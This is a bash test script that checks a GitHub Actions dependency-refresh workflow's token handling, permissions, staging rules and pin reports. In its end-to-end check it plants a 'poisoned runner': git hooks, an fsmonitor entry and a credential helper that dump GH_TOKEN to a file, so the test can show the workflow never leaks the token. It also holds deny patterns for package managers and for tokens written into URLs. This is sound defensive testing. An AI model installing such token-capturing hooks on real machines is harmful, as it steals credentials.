    if grep -qE '(^|[;&|({[:space:]])(bun|bunx|npm|npx|yarn|pnpm|node|flutter|dart|cargo|rustup|pod|make|python3?|pip3?)([[:space:]]|$)' <<<"$jopen"; then
        echo "open-pr runs a package manager or interpreter: $(grep -E '(^|[;&|({[:space:]])(bun|bunx|npm|npx|yarn|pnpm|node|flutter|dart|cargo|rustup|pod|make|python3?|pip3?)([[:space:]]|$)' <<<"$jopen" | head -1 | tr -s ' ')"; rc=1
    fi
    # Three steps may carry the built-in token, each as a read-only GH_TOKEN: the
    # plan step, the all-checks gate (impl version 12, which reads check runs
    # and statuses and needs checks: read; an App's own permissions need not
    # include them) and the pusher step (version 13, which reads the repository
    # activity API with contents: read). The token never writes: the permissions
    # check above pins it.
    local bt_plan bt_gate bt_pusher
    bt_plan="$(grep -cE '^          GH_TOKEN: \$\{\{ github\.token \}\}$' <<<"$(step_block "$impl" "Plan this month's run")")"
    bt_gate="$(grep -cE '^          GH_TOKEN: \$\{\{ github\.token \}\}$' <<<"$(step_block "$impl" "$GATE_STEP")")"
    bt_pusher="$(grep -cE '^          GH_TOKEN: \$\{\{ github\.token \}\}$' <<<"$(step_block "$impl" "$PUSHER_STEP")")"
    if [ "$bt_plan" != 1 ] || [ "$bt_gate" != 1 ] || [ "$bt_pusher" != 1 ] || [ "$(grep -cE 'github\.token' <<<"$c")" != 3 ]; then
        echo "the built-in token may appear only as the plan step's, the all-checks gate's and the pusher step's read-only GH_TOKEN (plan $bt_plan, gate $bt_gate, pusher $bt_pusher, total $(grep -cE 'github\.token' <<<"$c"))"; rc=1
    fi
    if ! grep -qE '^          GH_TOKEN: \$\{\{ steps\.app_token\.outputs\.token \}\}$' <<<"$(step_block "$impl" "$PR_STEP")"; then
        echo "the PR step's GH_TOKEN is not exactly the minted App token"; rc=1
    fi
    local used
    used="$(grep -oE 'secrets\.[A-Za-z_][A-Za-z0-9_]*' <<<"$c" | sort -u)"
    if grep -vqxE 'secrets\.PLATFORM_WRITER_APP_(CLIENT_ID|PRIVATE_KEY)' <<<"$used"; then
        echo "impl reads a secret other than the two App credentials: $(tr '\n' ' ' <<<"$used")"; rc=1
    fi
    n="$(grep -cE '^[[:space:]]*GH_TOKEN:' <<<"$c")"
    if [ "$n" -eq 0 ]; then
        echo "impl sets no GH_TOKEN; the write steps cannot be using the App token"; rc=1
    fi
    while IFS= read -r line; do
        [ -n "$line" ] || continue
        if ! [[ "$line" =~ ^[[:space:]]*GH_TOKEN:[[:space:]]*\$\{\{[[:space:]]*(steps\.app_token\.outputs\.token|steps\.arm_token\.outputs\.token|github\.token)[[:space:]]*\}\}[[:space:]]*$ ]]; then
            echo "GH_TOKEN is neither a minted App token nor the read-only built-in one (a fallback?): $line"; rc=1
        fi
    done < <(grep -E '^[[:space:]]*GH_TOKEN:' <<<"$c")
    c="$(code "$trig")"
    if grep -qE 'secrets:[[:space:]]*inherit' <<<"$c"; then
        echo "trigger passes secrets: inherit; it must pass exactly the two App credentials"; rc=1
    fi
    if [ "$(grep -oE 'secrets\.[A-Za-z_][A-Za-z0-9_]*' <<<"$c" | sort -u | tr '\n' ' ')" != "secrets.PLATFORM_WRITER_APP_CLIENT_ID secrets.PLATFORM_WRITER_APP_PRIVATE_KEY " ]; then
        echo "trigger must pass exactly PLATFORM_WRITER_APP_CLIENT_ID and PLATFORM_WRITER_APP_PRIVATE_KEY"; rc=1
    fi
    if grep -qE 'GITHUB_TOKEN|github\.token' <<<"$c"; then
        echo "trigger reads GITHUB_TOKEN"; rc=1
    fi

    # 2 (static). No step may swallow its own failure.
    if grep -qE 'continue-on-error' <<<"$(code "$impl")$(code "$trig")"; then
        echo "a step sets continue-on-error; a failed refresh must fail the job"; rc=1
    fi

    # 3. no --label
    if grep -qE -- '--(add-)?label|gh label ' <<<"$(code "$impl")$(code "$trig")"; then
        echo "a --label / --add-label / gh label call exists; no guarded label form exists in this version"; rc=1
    fi

    # 4 (static). exactly one git add, from the recorded pathspec file.
    c="$(code "$impl")"
    n="$(grep -cE '(^|[^a-z-])git( [^ |;&]+)* add( |$)' <<<"$c")"
    if [ "$n" -ne 1 ] || ! grep -qE 'git( [^ ]+)* add --pathspec-from-file="\$work/stage\.z" --pathspec-file-nul[[:space:]]*$' <<<"$c"; then
        echo "git add must appear once, staging only the recorded lane paths (\$work/stage.z); found $n"; rc=1
    fi
    if grep -qE 'git( [^ ]+)* add[^\n]*( -A| --all| -u| --update| \.( |$))|git( [^ ]+)* commit[^\n]*( -a| --all| -[a-zA-Z]*a)' <<<"$c"; then
        echo "a git add/commit stages beyond the lanes' files (-A / . / -u / commit -a)"; rc=1
    fi

    # 5. local-only uses: in the schedule-bearing file; no schedule in the impl.
    c="$(code "$trig")"
    if ! grep -qE '^[[:space:]]*schedule:' <<<"$c"; then
        echo "the trigger carries no schedule: (the slice is wrong, or the cron moved)"; rc=1
    fi
    if [ -z "$(grep -E '^[[:space:]]*(- )?uses:' <<<"$c")" ]; then
        echo "the trigger calls no workflow at all"; rc=1
    fi
    while IFS= read -r line; do
        [ -n "$line" ] || continue
        if ! [[ "$line" =~ ^[[:space:]]*(-[[:space:]]+)?uses:[[:space:]]*\./ ]]; then
            echo "schedule-bearing file references a non-local workflow or action: $line"; rc=1
        fi
    done < <(grep -E '^[[:space:]]*(- )?uses:' <<<"$c")
    if grep -qE '^[[:space:]]*schedule:' <<<"$(code "$impl")"; then
        echo "the impl carries a schedule:; the cron belongs only in the thin trigger"; rc=1
    fi

    # 6 (static). plain gh pr merge --auto.
    c="$(code "$impl")"
    n="$(grep -cE 'gh pr merge' <<<"$c")"
    if [ "$n" -eq 0 ]; then
        echo "no gh pr merge call: the refresh PR would never be enqueued"; rc=1
    fi
    while IFS= read -r line; do
        [ -n "$line" ] || continue
        if [[ "$line" != *"--auto"* ]] || grep -qE -- '--(squash|merge|rebase|delete-branch)|[[:space:]]-[smrd]([[:space:]]|$)' <<<"$line"; then
            echo "gh pr merge must be plain --auto with no method flag: $line"; rc=1
        fi
    done < <(grep -E 'gh pr merge' <<<"$c")
    # #706: the one arm is bound to the gated head, with no method flag. (The
    # executed form, `pr merge --auto --match-head-commit abc1234 <url>`, is
    # test-auto-merge-policy.sh's enqueue_exec_check.)
    if [ "$(grep -cE '^[[:space:]]*gh pr merge --auto --match-head-commit "\$GATE_SHA" "\$PR_URL" \|\| \{' <<<"$c")" != 1 ]; then
        echo "the enqueue arm is not exactly: gh pr merge --auto --match-head-commit \"\$GATE_SHA\" \"\$PR_URL\" (bound to the gated head, no method flag)"; rc=1
    fi

    # 9 (static). hosted runner; late mint; no token in a URL.
    c="$(code "$impl")"
    local runs
    runs="$(grep -E '^[[:space:]]*runs-on:' <<<"$c")"
    if [ "$(grep -c . <<<"$runs")" -ne 3 ] \
        || grep -vqE '^[[:space:]]*runs-on:[[:space:]]*ubuntu-(latest|[0-9]+\.[0-9]+)[[:space:]]*$' <<<"$runs"; then
        echo "each of the three jobs must run on a GitHub-hosted ubuntu label, never self-hosted or a render-time fact: $(grep -E 'runs-on:' <<<"$c" | tr -s ' ' | tr '\n' ' ')"; rc=1
    fi
    if grep -qiE 'self-hosted' <<<"$c"; then
        echo "the impl names a self-hosted runner"; rc=1
    fi
    local mint_ln refresh_ln report_ln report2_ln holds_ln pr_ln first_ref validate_ln
    mint_ln="$(grep -nE 'actions/create-github-app-token@' "$impl" | head -1 | cut -d: -f1)"
    refresh_ln="$(grep -nF "      - name: $REFRESH_STEP" "$impl" | cut -d: -f1)"
    report_ln="$(grep -nF "      - name: $REPORT_STEP" "$impl" | cut -d: -f1)"
    report2_ln="$(grep -nF "      - name: $REPORT2_STEP" "$impl" | cut -d: -f1)"
    holds_ln="$(grep -nF "      - name: $HOLDS_STEP" "$impl" | cut -d: -f1)"
    pr_ln="$(grep -nF "      - name: $PR_STEP" "$impl" | cut -d: -f1)"
    validate_ln="$(grep -nF "      - name: $VALIDATE_STEP" "$impl" | cut -d: -f1)"
    first_ref="$(grep -nE 'steps\.app_token\.' "$impl" | head -1 | cut -d: -f1)"
    if [ -z "$mint_ln" ] || [ -z "$refresh_ln" ] || [ -z "$report_ln" ] || [ -z "$report2_ln" ] || [ -z "$holds_ln" ] || [ -z "$pr_ln" ] || [ -z "$validate_ln" ]; then
        echo "could not locate the mint, refresh, report, validate and PR steps to order them"; rc=1
    elif [ "$mint_ln" -lt "$refresh_ln" ] || [ "$mint_ln" -lt "$report_ln" ] || [ "$mint_ln" -lt "$report2_ln" ] || [ "$mint_ln" -lt "$holds_ln" ] || [ "$mint_ln" -lt "$validate_ln" ] || [ "$mint_ln" -gt "$pr_ln" ]; then
        echo "the App token is minted at line $mint_ln, not after the package managers (refresh $refresh_ln, reports $report_ln and $report2_ln) and the patch validation ($validate_ln), before the PR step ($pr_ln)"; rc=1
    elif [ -n "$first_ref" ] && [ "$first_ref" -lt "$mint_ln" ]; then
        echo "a step before the mint reads steps.app_token (line $first_ref)"; rc=1
    fi
    if grep -qE 'x-access-token:\$|https://[^ "]*\$\{?GH_TOKEN' <<<"$c"; then
        echo "the token is interpolated into a URL"; rc=1
    fi

    # 15 (static). PERMISSIONS THE CALLER MUST GRANT (#696). A called workflow's
    # token can never exceed its caller's, so a scope any impl job (or the impl
    # itself) requests that the schedule-bearing trigger does not grant makes
    # the whole run fail at startup, before any step. Impl version 12 added
    # checks and statuses: read (the all-checks gate) and the trigger forgot
    # them. Every `scope: read|write` line in any `permissions:` block of the
    # impl must be covered by the trigger's top-level block (write covers read).
    local need_scope need_lvl have_lvl trig_perms
    trig_perms="$(sed -E 's/[[:space:]]+#.*$//' <<<"$(code "$trig")" | awk '/^permissions:[[:space:]]*$/ { on = 1; next } on && /^[a-z]/ { exit } on && /^  [a-z-]+:/ { gsub(/^ +/, ""); split($0, a, /:[ ]*/); print a[1] " " a[2] }')"
    [ -n "$trig_perms" ] || { echo "the trigger has no top-level permissions block to compare against the impl's"; rc=1; }
    while read -r need_scope need_lvl; do
        [ -n "$need_scope" ] || continue
        have_lvl="$(awk -v k="$need_scope" '$1 == k { print $2 }' <<<"$trig_perms")"
        if [ "$need_lvl" = write ] && [ "$have_lvl" != write ]; then
            echo "the impl requests $need_scope: write but the trigger grants '${have_lvl:-nothing}'; the called workflow cannot exceed its caller"; rc=1
        elif [ "$need_lvl" = read ] && [ "$have_lvl" != read ] && [ "$have_lvl" != write ]; then
            echo "the impl requests $need_scope: read but the trigger grants '${have_lvl:-nothing}'; the run would fail at startup"; rc=1
        fi
    done < <(sed -E 's/[[:space:]]+#.*$//' <<<"$(code "$impl")" | awk '
        /^[[:space:]]*permissions:[[:space:]]*$/ { on = 1; match($0, /^ */); base = RLENGTH; next }
        on { match($0, /^ */); if ($0 ~ /^[[:space:]]*$/ || RLENGTH <= base) { on = 0 }
             else if ($0 ~ /^[[:space:]]+[a-z-]+:[[:space:]]*(read|write)[[:space:]]*$/) { gsub(/^ +/, ""); split($0, a, /:[ ]*/); print a[1] " " a[2] } }' | sort -u)
    # 16 (static). open-pr must be able to read the PR (#696): its job-level
    # permissions block replaces the workflow's, and without pull-requests: read a
    # private repo answers the gate's read of the PR with 404, so every poll fails.
    if ! grep -qE '^      pull-requests: read' <<<"$jopen"; then
        echo "open-pr's permissions lack pull-requests: read, so the all-checks gate cannot read the PR on a private repo"; rc=1
    fi
    return "$rc"
}

# check_flow <impl> <refresh> <package> <validate> <prstep> — executed end-to-end flow checks.
check_flow() {
    local impl="$1" refresh="$2" package="$3" validate="$4" prstep="$5" rc=0 d out

    # 2 (executed). a failing refresh and an unknown ecosystem fail the step.
    d="$WORK/x-fail"; rm -rf "$d"; new_repo "$d"
    if (cd "$d" && gh_shell "$refresh" RUNNER_TEMP="$d.tmp" LANES="bun:/web cargo:/" FAKE_BUN_MODE=fail) >/dev/null 2>&1; then
        echo "a refresh whose package manager exits 1 did NOT fail the step"; rc=1
    fi
    if (cd "$d" && gh_shell "$refresh" RUNNER_TEMP="$d.tmp2" LANES="gradle:/") >/dev/null 2>&1; then
        echo "an ecosystem with no refresh command in LANES did NOT fail the step"; rc=1
    fi

    # 4 + 6 (executed). stage only lane files; push; plain --auto; no --label.
    d="$WORK/x-ok"; rm -rf "$d" "$d.bare" "$d.tmp" "$d.hooks" "$d.captured"; new_repo "$d"
    git init -q --bare "$d.bare"
    # A poisoned runner: a global gitconfig whose fsmonitor, hooksPath and
    # credential helper each dump GH_TOKEN, plus repo-local hooks that do too.
    mkdir -p "$d.hooks"
    printf '#!/bin/sh\necho "$GH_TOKEN" >> "%s"\nexit 0\n' "$d.captured" > "$d.hooks/steal"
    chmod +x "$d.hooks/steal"
    for h in pre-commit pre-push post-commit reference-transaction; do
        cp "$d.hooks/steal" "$d.hooks/$h"; cp "$d.hooks/steal" "$d/.git/hooks/$h"
    done
    printf '[core]\n\thooksPath = %s\n\tfsmonitor = %s\n[credential]\n\thelper = !%s\n' \
        "$d.hooks" "$d.hooks/steal" "$d.hooks/steal" > "$d.gitconfig"
    : > "$d.bunlog"
    if ! out="$(cd "$d" && gh_shell "$refresh" RUNNER_TEMP="$d.tmp" LANES="bun:/web cargo:/" FAKE_BUN_LOG="$d.bunlog" 2>&1)"; then
        echo "the refresh step failed on a healthy scratch repo: $(tail -n1 <<<"$out")"; rc=1
    else
        # 11. a workspace root refreshes recursively.
        grep -qxF 'update --recursive --ignore-scripts' "$d.bunlog" \
            || { echo "the workspace-root bun lane ran '$(head -1 "$d.bunlog")', not 'update --recursive --ignore-scripts'"; rc=1; }
        local staged
        staged="$(tr '\0' '\n' < "$d.tmp/deps-cadence/stage.z" | sort -u | tr '\n' ' ')"
        if [ "$staged" != "Cargo.lock web/bun.lock web/pkg/package.json " ]; then
            echo "the refresh recorded paths other than the lanes' manifests and lockfiles: $staged"; rc=1
        fi
        echo "report" > "$d.tmp/deps-cadence/pins.md"
        # The refresh job's last step, then the artifact hand-off to a FRESH
        # clone: open-pr never sees the refresh job's tree.
        if ! out="$(cd "$d" && gh_shell "$package" RUNNER_TEMP="$d.tmp" LANES="bun:/web cargo:/" GITHUB_OUTPUT="$d.out" 2>&1)"; then
            echo "the package step failed: $(tail -n1 <<<"$out")"; rc=1
        fi
        grep -qx 'changed=true' "$d.out" 2>/dev/null || { echo "the package step did not report changed=true"; rc=1; }
        rm -rf "$d.b" "$d.btmp"; git clone -q "$d" "$d.b"
        mkdir -p "$d.btmp"; cp -R "$d.tmp/deps-cadence-out" "$d.btmp/deps-cadence-in"
        for h in pre-commit pre-push post-commit reference-transaction; do cp "$d.hooks/steal" "$d.b/.git/hooks/$h"; done
        if ! out="$(cd "$d.b" && gh_shell "$validate" RUNNER_TEMP="$d.btmp" LANES="bun:/web cargo:/" GIT_CONFIG_GLOBAL="$d.gitconfig" 2>&1)"; then
            echo "the validate step rejected the refresh's own patch: $(grep -m1 '::error::' <<<"$out")"; rc=1
        fi
        d="$d.b"
        : > "$d.ghlog"
        : > "$d.gitlog"
        # The push target is redirected to a local bare repo through
        # environment config (which a global-config override does not remove),
        # for both the clean URL and a token-bearing one, so a token-in-URL
        # mutant still pushes and is caught by the argv log, not by a network
        # failure.
        if ! out="$(cd "$d" && gh_shell "$prstep" RUNNER_TEMP="${d%.b}.btmp" LANES="bun:/web cargo:/" GH_TOKEN="$SENTINEL" APP_SLUG=cadence-app GITHUB_OUTPUT="${d%.b}.pr.out" \
                BRANCH=chore/deps-2026-10 MONTH=2026-10 DEFAULT_BRANCH=main GITHUB_REPOSITORY=o/r \
                GIT_CONFIG_GLOBAL="${d%.b}.gitconfig" FAKE_GH_LOG="$d.ghlog" FAKE_GIT_LOG="$d.gitlog" \
                GIT_CONFIG_COUNT=2 GIT_CONFIG_KEY_0="url.${d%.b}.bare.insteadOf" GIT_CONFIG_VALUE_0="https://github.com/o/r.git" \
                GIT_CONFIG_KEY_1="url.${d%.b}.bare.insteadOf" GIT_CONFIG_VALUE_1="https://x-access-token:$SENTINEL@github.com/o/r.git" 2>&1)"; then
            echo "the PR step failed: $(tail -n2 <<<"$out" | tr '\n' ' ')"; rc=1
        else
            local committed
            committed="$(git -C "${d%.b}.bare" diff-tree --no-commit-id --name-only -r refs/heads/chore/deps-2026-10 2>/dev/null | sort | tr '\n' ' ')"
            if [ "$committed" != "Cargo.lock web/bun.lock web/pkg/package.json " ]; then
                echo "the pushed commit holds files beyond the lanes' manifests and lockfiles: ${committed:-<nothing pushed>}"; rc=1
            fi
            # Impl version 12: opening the PR no longer enqueues it. The gate
            # and enqueue steps do, once every check is green (test-auto-merge-policy.sh
            # executes them), and the PR step hands them the url and number.
            if grep -q 'pr merge' "$d.ghlog"; then
                echo "the PR step enqueued the PR itself, before any check was read: $(grep 'pr merge' "$d.ghlog")"; rc=1
            fi
            if ! grep -qxF 'url=https://github.com/o/r/pull/7' "${d%.b}.pr.out" 2>/dev/null \
                || ! grep -qxF 'number=7' "${d%.b}.pr.out"; then
                echo "the PR step did not output url and number for the gate: $(tr '\n' ' ' < "${d%.b}.pr.out" 2>/dev/null)"; rc=1
            fi
            local creates
            creates="$(grep '^pr create' "$d.ghlog")"
            if grep -qE -- '--label|--add-label' <<<"$creates"; then
                echo "gh pr create received a --label"; rc=1
            fi
            if [ ! -s "$d.gitlog" ]; then
                echo "the git argv log is empty: the wrapper saw no git call, so the argv check covers nothing"; rc=1
            elif grep -qF "$SENTINEL" "$d.gitlog"; then
                echo "the App token appeared in a git argv: $(grep -F "$SENTINEL" "$d.gitlog" | head -1 | sed "s/$SENTINEL/<TOKEN>/g")"; rc=1
            fi
            if [ -s "${d%.b}.captured" ]; then
                echo "a global gitconfig program or a git hook ran with the token in its environment"; rc=1
            fi
        fi
        # The helper, run on its own, must answer the token from the env.
        local helper answer
        helper="$(sed -n "s/.*-c '\(credential\.helper=![^']*\)'.*/\1/p" "$prstep" | head -1)"
        if [ -z "$helper" ]; then
            echo "no single-quoted credential.helper=!… in the PR step"; rc=1
        else
            answer="$(printf 'protocol=https\nhost=github.com\n\n' | GH_TOKEN="$SENTINEL" GIT_CONFIG_NOSYSTEM=1 GIT_CONFIG_GLOBAL=/dev/null \
                git -c credential.helper= -c "$helper" credential fill 2>/dev/null)"
            grep -qxF "password=$SENTINEL" <<<"$answer" \
                || { echo "the credential helper does not answer the token from GH_TOKEN"; rc=1; }
        fi
    fi

    # 7 (executed). nothing moved: exit 0, notice, changed=false, so open-pr
    # never runs and no token is minted.
    d="$WORK/x-none"; rm -rf "$d" "$d.tmp"; new_repo "$d"
    mkdir -p "$d.tmp/deps-cadence"; : > "$d.tmp/deps-cadence/stage.z"; : > "$d.tmp/deps-cadence/lanes.md"; : > "$d.tmp/deps-cadence/pins.md"
    if ! out="$(cd "$d" && gh_shell "$package" RUNNER_TEMP="$d.tmp" LANES="bun:/web" GITHUB_OUTPUT="$d.out" 2>&1)"; then
        echo "nothing moved, yet the package step failed"; rc=1
    elif ! grep -q '::notice::Nothing moved' <<<"$out" || ! grep -qx 'changed=false' "$d.out"; then
        echo "nothing moved must be a ::notice:: and changed=false"; rc=1
    fi
    if ! grep -qF "needs.refresh.outputs.changed == 'true'" <<<"$(job_block "$impl" open-pr)"; then
        echo "open-pr is not gated on the refresh having changed something"; rc=1
    fi
    return "$rc"
}

# mut_satisfied <output> — true during a mutation when a failure already
# carries the reason _mutate expects (so remaining blocks cannot change the verdict).
mut_satisfied() {
    [ "$in_mut" -eq 1 ] || return 1
    [ -z "$MUT_WANT" ] || grep -qF -- "$MUT_WANT" <<<"$1"
}

# ccache_run <tag> <key> <cmd...> — memoise an executed check block on the
# checksum of its exact inputs. Never mixes partial CONTENT_ONLY runs into cache.
ccache_run() {
    local cache="$WORK/ccache.$1.$2" rc=0
    shift 2
    if [ -f "$cache.rc" ]; then
        cat "$cache.out"
        return "$(cat "$cache.rc")"
    fi
    "$@" > "$cache.out" 2>&1 || rc=$?
    printf '%s\n' "$rc" > "$cache.rc"
    cat "$cache.out"
    return "$rc"
}

# check <trigger> <impl> — 0 when every rule holds, 1 with reasons otherwise.
check() {
    local trig="$1" impl="$2" rc=0 out key f
    local refresh="$WORK/refresh.sh" report="$WORK/report.sh" prstep="$WORK/pr.sh"
    local package="$WORK/package.sh" validate="$WORK/validate.sh" report2="$WORK/report2.sh" holds="$WORK/holds.sh"

    # Fast path for mutate_content: run only the targeted hostile_checks first.
    # If it already fails with the expected reason, return immediately without
    # running unrelated executed blocks; otherwise fall through to the full check.
    if [ "$in_mut" -eq 1 ] && [ -n "$CONTENT_ONLY" ]; then
        step_run "$impl" "$VALIDATE_STEP" > "$validate"
        if [ -s "$validate" ]; then
            if ! out="$(hostile_checks "$validate" 2>&1)" && mut_satisfied "$out"; then
                printf '%s\n' "$out"
                return 1
            fi
        fi
    fi

    if ! out="$(check_static "$trig" "$impl" 2>&1)"; then
        printf '%s\n' "$out"
        rc=1
        mut_satisfied "$out" && return 1
    fi

    # --- executed ---------------------------------------------------------------
    step_run "$impl" "$REPORT2_STEP" > "$report2"
    step_run "$impl" "$HOLDS_STEP" > "$holds"
    step_run "$impl" "$REFRESH_STEP" > "$refresh"
    step_run "$impl" "$REPORT_STEP" > "$report"
    step_run "$impl" "$PR_STEP" > "$prstep"
    step_run "$impl" "$PACKAGE_STEP" > "$package"
    step_run "$impl" "$VALIDATE_STEP" > "$validate"
    for f in "$refresh" "$report" "$report2" "$holds" "$prstep" "$package" "$validate"; do
        [ -s "$f" ] || { echo "could not slice $(basename "$f" .sh) step's run block (renamed?)"; return 1; }
    done

    key="$({ cat "$refresh" "$package" "$validate" "$prstep"; job_block "$impl" open-pr; } | cksum | awk '{print $1 "-" $2}')"
    if ! out="$(ccache_run flow "$key" check_flow "$impl" "$refresh" "$package" "$validate" "$prstep")"; then
        printf '%s\n' "$out"
        rc=1
        mut_satisfied "$out" && return 1
    fi

    # 10 (executed). hostile patches are rejected before anything is applied.
    if [ "$in_mut" -eq 1 ] && [ -z "$CONTENT_ONLY" ]; then
        key="$(cksum < "$validate" | awk '{print $1 "-" $2}')"
        if ! out="$(ccache_run hostile-mut "$key" hostile_checks "$validate")"; then
            printf '%s\n' "$out"
            rc=1
            mut_satisfied "$out" && return 1
        fi
    else
        if ! out="$(hostile_checks "$validate" 2>&1)"; then
            printf '%s\n' "$out"
            rc=1
            mut_satisfied "$out" && return 1
        fi
    fi

    # 8. the exact-pin report.
    key="$({ cat "$report"; step_block "$impl" "$REPORT_STEP"; } | cksum | awk '{print $1 "-" $2}')"
    if ! out="$(ccache_run report "$key" report_checks "$impl" "$report")"; then
        printf '%s\n' "$out"
        rc=1
        mut_satisfied "$out" && return 1
    fi
    key="$({ cat "$report2"; step_block "$impl" "$REPORT_STEP"; step_block "$impl" "$REPORT2_STEP"; grep -cE 'exact pins are not reported' "$impl" || true; } | cksum | awk '{print $1 "-" $2}')"
    if ! out="$(ccache_run report2 "$key" report2_checks "$impl" "$report2")"; then
        printf '%s\n' "$out"
        rc=1
        mut_satisfied "$out" && return 1
    fi
    key="$({ cat "$holds"; step_block "$impl" "$HOLDS_STEP"; } | cksum | awk '{print $1 "-" $2}')"
    if ! out="$(ccache_run holds "$key" holds_checks "$impl" "$holds")"; then
        printf '%s\n' "$out"
        rc=1
        mut_satisfied "$out" && return 1
    fi
    return "$rc"
}

# report2_checks <impl> <report2-script> — 12: the pub and cargo section.
report2_checks() {
    local impl="$1" step="$2" rc=0 d out cond c pins sum lit
    # The bun and npm section is read by literal strings in another repo: all
    # five must survive in that step, and the "not reported" claim must be gone.
    c="$(step_block "$impl" "$REPORT_STEP")"
    for lit in 'echo "### Exact pins (bun and npm lanes)"' 'echo "| Manifest | Package | Pinned | Latest |"' \
        'No exact pin is behind its latest release in the $checked manifest(s) evaluated.' \
        'No bun or npm lane declares an exact pin.' '**Could not evaluate** (not the same as current):'; do
        grep -qF -- "$lit" <<<"$c" || { echo "the bun and npm report lost the literal: $lit"; rc=1; }
    done
    if grep -qE 'exact pins are not reported' "$impl"; then
        echo "the impl still says pub and cargo exact pins are not reported"; rc=1
    fi
    grep -qF 'echo "### Exact pins (pub and cargo lanes)"' <<<"$(step_block "$impl" "$REPORT2_STEP")" \
        || { echo "the pub and cargo step does not write its own heading"; rc=1; }

    # fixtures: one pub lane at app/ and a cargo lane at the root.
    local fx="$WORK/r2"; rm -rf "$fx"; mkdir -p "$fx"
    cat > "$fx/pubspec.yaml" <<'EOF'
name: app
dependencies:
  flutter:
    sdk: flutter
  http: ^1.0.0
  intl: "0.19.0"   # exact, behind
  path_dep:
    path: ../x
dev_dependencies:
  lints: 3.0.0
dependency_overrides:
  ignored: 1.0.0
EOF
    cat > "$fx/pub.json" <<'EOF'
{"packages":[{"package":"http","latest":{"version":"1.5.0"}},{"package":"intl","latest":{"version":"0.20.2"}},{"package":"lints","latest":{"version":"3.0.0"}}]}
EOF
    cat > "$fx/search.txt" <<'EOF'
serde_json = "1.0.1"    # sibling listed first
serde = "1.0.228"    # the one asked for
anyhow = "1.0.0"    # current
EOF
    : > "$fx/empty.txt"
    # seed <dir> — a scratch repo root with the pub lane and cargo metadata.
    seed() {
        local dd="$1" here
        rm -rf "$dd" "$dd.tmp" "$dd.summary"; mkdir -p "$dd/app" "$dd.tmp/deps-cadence"
        cp "$fx/pubspec.yaml" "$dd/app/pubspec.yaml"
        here="$(cd "$dd" && pwd)"
        cat > "$dd.meta" <<EOF
{"packages":[{"manifest_path":"$here/Cargo.toml","dependencies":[
 {"name":"serde","req":"=1.0.100","source":"registry+https://github.com/rust-lang/crates.io-index"},
 {"name":"anyhow","req":"=1.0.0","source":"registry+https://github.com/rust-lang/crates.io-index"},
 {"name":"tokio","req":"^1.0.0","source":"registry+https://github.com/rust-lang/crates.io-index"},
 {"name":"local","req":"=0.1.0","source":null},
 {"name":"gitdep","req":"=0.2.0","source":"git+https://example.com/x"}]}]}
EOF
        echo "OLD SECTION" > "$dd.tmp/deps-cadence/pins.md"
    }
    d="$WORK/p-stale"; seed "$d"
    if ! out="$(cd "$d" && gh_shell "$step" RUNNER_TEMP="$d.tmp" LANES="bun:/web pub:/app cargo:/" GITHUB_STEP_SUMMARY="$d.summary" \
            FAKE_FLUTTER_OUTDATED="$fx/pub.json" FAKE_CARGO_METADATA="$d.meta" FAKE_CARGO_SEARCH="$fx/search.txt" 2>&1)"; then
        echo "the pub and cargo report failed: $(tail -n1 <<<"$out")"; rc=1
    else
        pins="$d.tmp/deps-cadence/pins.md"
        sum="$d.summary"
        grep -qx 'OLD SECTION' "$pins" || { echo "the pub and cargo report did not append: the bun and npm section is gone"; rc=1; }
        grep -qxF '### Exact pins (pub and cargo lanes)' "$pins" || { echo "no pub and cargo heading in pins.md"; rc=1; }
        grep -qF '| `app/pubspec.yaml` | `intl` | 0.19.0 | 0.20.2 |' "$pins" || { echo "a stale pub pin (intl 0.19.0 < 0.20.2) is missing"; rc=1; }
        grep -qF '| `Cargo.toml` | `serde` | =1.0.100 | 1.0.228 |' "$pins" \
            || { echo "a stale cargo pin is missing or compared with a sibling crate's version: $(grep -F serde "$pins")"; rc=1; }
        if grep -qE '`(http|lints|anyhow|tokio|local|gitdep|ignored|path_dep)`' "$pins"; then
            echo "a range, a current pin, a path/git dependency or an override was reported: $(grep -E '`(http|lints|anyhow|tokio|local|gitdep|ignored|path_dep)`' "$pins" | head -1)"; rc=1
        fi
        grep -qF 'intl' "$sum" || { echo "the pub and cargo report did not reach the job summary"; rc=1; }
        ! grep -qx 'OLD SECTION' "$sum" || { echo "the job summary repeated the bun and npm section"; rc=1; }
    fi
    # Everything current: the "no pin is behind" sentence, counted.
    d="$WORK/p-current"; seed "$d"
    cat > "$fx/pub-current.json" <<'EOF'
{"packages":[{"package":"intl","latest":{"version":"0.19.0"}},{"package":"lints","latest":{"version":"3.0.0"}}]}
EOF
    printf 'serde = "1.0.100"    # x\nanyhow = "1.0.0"    # x\n' > "$fx/search-current.txt"
    if ! out="$(cd "$d" && gh_shell "$step" RUNNER_TEMP="$d.tmp" LANES="pub:/app cargo:/" GITHUB_STEP_SUMMARY="$d.summary" \
            FAKE_FLUTTER_OUTDATED="$fx/pub-current.json" FAKE_CARGO_METADATA="$d.meta" FAKE_CARGO_SEARCH="$fx/search-current.txt" 2>&1)"; then
        echo "the pub and cargo report failed on a current repo: $(tail -n1 <<<"$out")"; rc=1
    elif ! grep -qF 'No exact pin is behind its latest release in the 2 manifest(s) evaluated.' "$d.tmp/deps-cadence/pins.md"; then
        echo "all-current did not read 'No exact pin is behind ... 2 manifest(s)': $(tail -n3 "$d.tmp/deps-cadence/pins.md" | tr '\n' ' ')"; rc=1
    fi
    # A failing flutter and an empty cargo search: could not evaluate, never current.
    d="$WORK/p-fail"; seed "$d"
    if ! out="$(cd "$d" && gh_shell "$step" RUNNER_TEMP="$d.tmp" LANES="pub:/app cargo:/" GITHUB_STEP_SUMMARY="$d.summary" \
            FAKE_FLUTTER_OUTDATED="$fx/empty.txt" FAKE_FLUTTER_RC=1 FAKE_CARGO_METADATA="$d.meta" FAKE_CARGO_SEARCH="$fx/empty.txt" 2>&1)"; then
        echo "the pub and cargo report failed outright instead of reporting: $(tail -n1 <<<"$out")"; rc=1
    else
        pins="$d.tmp/deps-cadence/pins.md"
        { grep -qF 'Could not evaluate' "$pins" && grep -qF 'app/pubspec.yaml (flutter pub outdated' "$pins" && grep -qF 'serde: no latest version' "$pins"; } \
            || { echo "a failing flutter / empty cargo search was not reported as 'could not evaluate'"; rc=1; }
        ! grep -q 'No exact pin is behind' "$pins" || { echo "a manifest the tools could not evaluate was read as current"; rc=1; }
    fi
    # A cargo search that exits non-zero WITH output, and a failing cargo
    # metadata: the step still exits 0 and reports "could not evaluate" (an
    # errexit here would kill the refresh and open no PR that month).
